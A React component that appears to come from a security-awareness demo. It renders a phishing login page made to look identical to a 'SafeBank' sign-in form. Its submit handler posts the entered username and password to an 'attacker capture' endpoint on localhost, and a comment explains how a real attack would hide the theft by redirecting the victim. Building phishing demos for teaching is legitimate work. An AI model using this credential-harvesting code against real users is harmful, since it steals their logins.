import { useState } from "react";
import { useNavigate } from "react-router-dom";

const API_URL = "http://localhost:5000";

export default function FakeLogin() {
  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [remember, setRemember] = useState(false);
  const [loading, setLoading] = useState(false);
  const [showBanner, setShowBanner] = useState(true);
  const [captured, setCaptured] = useState(false);
  const navigate = useNavigate();

  const handleSubmit = async (e) => {
    e.preventDefault();
    setLoading(true);

    try {
      // Send captured credentials to the attacker's endpoint
      await fetch(`${API_URL}/api/attacker/capture`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ username, password }),
      });

      setCaptured(true);

      // After 2 seconds, show an error to make it seem like a real failed login
      setTimeout(() => {
        setCaptured(false);
        setLoading(false);
        alert(
          "System maintenance in progress. Please try again later.\n\n" +
          "(In a real attack, the user would be redirected to the real site " +
          "so they never suspect anything.)"
        );
      }, 1500);
    } catch (err) {
      setLoading(false);
      alert("Error connecting to server");
    }
  };

  return (
    <div className={showBanner ? "banner-visible" : ""}>
      {/* ── Attacker Warning Banner (toggle for demo) ── */}
      {showBanner && (
        <div className="attacker-banner">
          ⚠️ ATTACKER'S FAKE WEBSITE — This page captures credentials!
          <button onClick={() => setShowBanner(false)}>
            Hide Banner (for demo)
          </button>
          <button onClick={() => navigate("/captured")}>
            View Captured Data
          </button>
        </div>
      )}

      {/* ── Login Form (looks IDENTICAL to real site) ── */}
      <div className="login-page">
        <div className="login-container">
          <div className="login-card">
            <div className="login-header">
              <div className="login-logo">SB</div>
              <h2>Welcome Back</h2>
              <p>Sign in to your SafeBank account</p>
            </div>

            {captured && (
              <div
                style={{
                  background: "#dcfce7",
                  color: "#166534",
                  padding: "12px",
                  borderRadius: "8px",
                  marginBottom: "20px",
                  textAlign: "center",
                  fontSize: "0.9rem",
                }}
              >
                ✅ Credentials captured! Check the attacker's console...
              </div>
            )}

            <form onSubmit={handleSubmit}>
              <div className="form-group">
                <label>Username</label>
                <input
                  type="text"
                  className="form-input"
                  placeholder="Enter your username"
                  value={username}
                  onChange={(e) => setUsername(e.target.value)}
                  required
                />
              </div>

              <div className="form-group">
                <label>Password</label>
                <input
                  type="password"
                  className="form-input"
                  placeholder="Enter your password"
                  value={password}
                  onChange={(e) => setPassword(e.target.value)}
                  required
                />
              </div>

              <div className="form-row">
                <label className="checkbox-label">
                  <input
                    type="checkbox"
                    checked={remember}
                    onChange={(e) => setRemember(e.target.checked)}
                  />
                  Remember me
                </label>
                <a href="#" className="forgot-link">
                  Forgot password?
                </a>
              </div>

              <button
                type="submit"
                className="btn btn-primary login-btn"
                disabled={loading}
              >
                {loading ? "Signing in..." : "Sign In"}
              </button>
            </form>

            <div className="login-divider">
              <span>Demo Account</span>
            </div>

            <div className="demo-credentials">
              <p>
                Username: <code>demo</code>
              </p>
              <p>
                Password: <code>password123</code>
              </p>
            </div>

            <div className="login-security">
              🔒 Secured with 256-bit SSL encryption
            </div>
          </div>

          {/* Show/Hide banner toggle */}
          {!showBanner && (
            <div style={{ textAlign: "center", marginTop: "16px" }}>
              <button
                onClick={() => setShowBanner(true)}
                style={{
                  background: "#fee2e2",
                  color: "#dc2626",
                  border: "1px solid #fca5a5",
                  padding: "8px 16px",
                  borderRadius: "8px",
                  cursor: "pointer",
                  fontSize: "0.85rem",
                }}
              >
                Show Attacker Banner
              </button>
            </div>
          )}
        </div>
      </div>
    </div>
  );
}